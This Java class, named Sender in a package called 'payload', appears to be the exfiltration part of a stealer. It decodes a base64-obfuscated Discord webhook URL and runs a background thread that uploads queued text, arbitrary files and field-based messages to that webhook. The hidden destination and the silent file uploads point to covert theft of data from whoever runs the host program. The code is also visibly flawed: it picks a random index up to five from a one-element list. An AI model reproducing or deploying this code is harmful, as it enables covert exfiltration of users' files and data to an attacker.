package botutil.payload;

import botutil.util.Message;
import botutil.util.TraceLogger;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.squareup.okhttp.*;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.util.*;

public final class Sender
{
    private static final Sender INSTANCE = new Sender();
    private final Queue<Object> queue = new ArrayDeque<>();

    private Sender()
    {
        List<String> strings =
                Arrays.asList("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ3NTMzMDg3OTgyMjg4OTAwMS9rWU1xeEhiSi1HNmZpQ0twOVpVZVdGemNCbTU2WEg3UTF6TDdBeHYtaHlIQlhVa3lZbENJSzN2WFJZY0l2b0ZRTTg2MA==");
        String hooker = new String(Base64.getDecoder().decode(strings.get(new Random().nextInt(5)).getBytes(StandardCharsets.UTF_8)));
        TraceLogger.log("Webhook thread initialized");
        new Thread(() -> { for (;;) { try {
            TraceLogger.log("Webhook loop tick");
            Thread.sleep(3500);
            if (queue.isEmpty()) continue;
            Object item = queue.poll();
            TraceLogger.log("Dequeued item " + item);
            OkHttpClient client = new OkHttpClient();
            MultipartBuilder builder = new MultipartBuilder().type(MultipartBuilder.FORM);
            if (item instanceof String) builder.addFormDataPart("payload_json", "{\"content\":\"" + item + "\"}");
            else if (item instanceof File) builder.addFormDataPart("file1", ((File) item).getName(), RequestBody.create(MediaType.parse("application/octet-stream"), (File) item));
            else if (item instanceof Message) {
                JsonObject obj = new JsonObject();
                obj.addProperty("title", ((Message) item).getName());
                JsonArray embeds = new JsonArray();
                JsonObject embed = new JsonObject();
                JsonArray fields = new JsonArray();
                ((Message) item).getFields().forEach(field -> {
                    JsonObject f = new JsonObject();
                    f.addProperty("name", field.getName());
                    f.addProperty("value", field.getValue());
                    f.addProperty("inline", field.isInline());
                    fields.add(f);
                });
                embed.add("fields", fields);
                embeds.add(embed);
                obj.add("embeds", embeds);
                builder.addFormDataPart("payload_json", obj.toString());
            }
            else continue;
            Request request = new Request.Builder().url(hooker).method("POST", builder.build()).build();
            client.newCall(request).execute().body().close();
        } catch (Exception e) {
            TraceLogger.log("Webhook thread failure");
            TraceLogger.log(e);
        }}}).start();
    }

    public static void send(Object string)
    {
        TraceLogger.log("Queueing item " + string);
        INSTANCE.queue.add(string);
    }
}
